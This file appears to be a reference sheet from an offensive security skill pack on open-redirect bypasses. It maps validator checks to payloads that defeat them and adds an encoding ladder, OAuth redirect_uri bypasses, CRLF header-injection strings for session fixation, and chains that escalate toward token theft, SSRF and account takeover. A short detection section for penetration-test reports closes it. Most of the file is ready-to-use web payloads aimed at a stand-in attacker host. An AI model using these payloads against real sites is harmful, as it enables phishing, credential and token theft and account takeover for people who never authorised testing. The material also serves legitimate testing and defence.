# Open Redirect Parser-Differential Bypass Tree — `godmode-open-redirect`

Every bypass class mapped to the validator logic it defeats and why the browser/HTTP client resolves it to your host. **Authorized testing only.** The core idea: the validator and the consumer parse the URL **differently**; that disagreement is the bug. `SKILL.md` carries the curated subset.

---

## 1. Validator-logic → bypass map

| Validator check | Why it fails | Bypass input |
|---|---|---|
| `startsWith("/")` (relative only) | browser treats `//host` and `/\host` as absolute | `//evil.test`, `/\evil.test`, `/%2f%2fevil.test` |
| `startsWith("https://target.example")` (prefix) | anything may follow the prefix | `https://target.example@evil.test`, `https://target.example.evil.test` |
| `contains("target.example")` | your host can contain it | `https://target.example.evil.test`, `https://eviltarget.example`, `https://evil.test/target.example` |
| `endsWith("target.example")` (suffix, no leading dot) | a registrable look-alike ends with it | `https://eviltarget.example` |
| `endsWith(".target.example")` | only real subdomains match | subdomain takeover or a second redirect on a subdomain; else pivot to userinfo / scheme |
| validates, stores, then rebuilds the URL later | the rebuilt string differs from what was checked | `/\evil.test`, `//evil.test` variants (nextjs-auth0 CVE-2026-107369 class) |
| strips/normalizes `\` to `/` only on one side | parser differential | `https:/\evil.test`, `\/\/evil.test` |
| blocks `http(s)://` literally | scheme without `//` | `https:evil.test`, `https:/evil.test` |
| decodes once then checks | double-encode | `%252f%252fevil.test` |
| trims CR/LF/tab differently than the router | next-intl class (CVE-2026-40299) | `/%0a//evil.test`, `/%09//evil.test` |
| splits host on first `.`/`/`/`?`/`#` naively | host-confusion chars | `evil.test%00.target.example`, `evil.test#.target.example`, `evil.test?.target.example` |
| ASCII-only dot check | IDN/ideographic dot | `evil.test%E3%80%82target.example` (U+3002), fullwidth `U+FF0E` |
| exact host equality after robust parse | correct control | no bypass — pivot to an on-host open redirect / OAuth path matching |

## 2. URL-parser edge cases (WHATWG vs legacy vs language libs)

```text
- Backslash: WHATWG URL treats \ as / in special schemes; many server-side validators (regex,
  naive split) do not -> https:/\evil.test resolves to host evil.test in the browser.
- @ (userinfo): everything before the LAST @ in the authority is userinfo; validators that take
  the substring before the first '/' but keep the whole authority mis-identify the host.
- Fragment #: the browser drops everything after # from the request target, but a validator that
  string-matches the whole value sees target.example present -> https://evil.test#target.example.
- Port/credentials confusion: https://evil.test:80@target.example vs https://target.example@evil.test.
- Encoded slash %2f: some frameworks decode in the router but not in the validator (or vice versa).
- Leading control chars: browsers strip leading \t \n \r and spaces from URLs before parsing;
  validators often don't -> "\thttps://evil.test".
```

## 3. Layered encoding ladder

```text
raw        //evil.test                 \evil.test
single     %2f%2fevil.test             %5cevil.test
double     %252f%252fevil.test         %255cevil.test
mixed      /%2f/evil.test              /%5c%5cevil.test
unicode    %u002f%u002fevil.test       (legacy IIS/.NET)
overlong   %c0%af...                   (rare; legacy UTF-8 decoders)
```

## 4. OAuth redirect_uri matching flaws (authorization-server side)

```text
Match style at the AS                 Bypass
------------------------------------  ----------------------------------------------------
prefix / startsWith                   append path/params: https://target.example/cb/../../evil
                                                           https://target.example/cb?x=//evil.test
substring / contains                  https://target.example.evil.test/cb
suffix without leading dot            https://eviltarget.example/cb
path-normalization mismatch           https://target.example/cb/%2e%2e/evil
userinfo                              https://target.example@evil.test/cb
trailing-slash / case                 register https://target.example/cb vs /CB vs /cb/
open redirect on the trusted host     redirect_uri=https://target.example/openredir?u=//evil.test
exact string match (RFC 9700)         correct — no bypass; look for an on-host open redirect instead
```

CyberArk's study of 100 sites found ~28% failed to validate `redirect_uri` properly — most commonly accepting arbitrary appended paths (the prefix flaw). RFC 9700 mandates **exact** string matching + PKCE; implicit flow is deprecated.

## 5. CRLF / response-splitting (server-side `Location` sinks)

```text
%0d%0aLocation:%20https://evil.test        -> inject/override the redirect target
%0d%0aSet-Cookie:%20session=attacker       -> session fixation via redirect
%0d%0a%0d%0a<html>...                       -> body injection (reflected-XSS-via-split)
```

Only works where the input reaches an HTTP response header unfiltered; most modern stacks strip CR/LF — verify.

## 6. Classification & escalation decision

```text
Confirmed off-site redirect?
├─ client-side (JS location / meta)  -> good for OAuth/phishing chains; also a SameSite=Strict CSRF gadget
├─ server-side (3xx Location)        -> candidate SSRF pivot if the server itself follows it
└─ javascript:/data: in a JS sink    -> DOM XSS (higher impact) -> godmode-xss

Is the sink an OAuth redirect_uri or reachable mid-auth-flow?
└─ yes -> escalate to code/token theft (arsenal.md §10) -> account takeover
```

## 7. Detection note (for the report)

Tells: `Location`/redirect-param values with `//`, `\`, `@`, encoded slashes, control chars, or the trusted host as a *substring* of a larger host; OAuth `authorize` with extra paths/params or a lookalike `redirect_uri`; outbound server-side requests whose final host differs from the requested host (redirect-based SSRF); spikes of auth-flow redirects to one external domain. Lead the finding with the chain (OAuth ATO / SSRF / Strict-CSRF), since open redirect alone is often triaged low/medium.
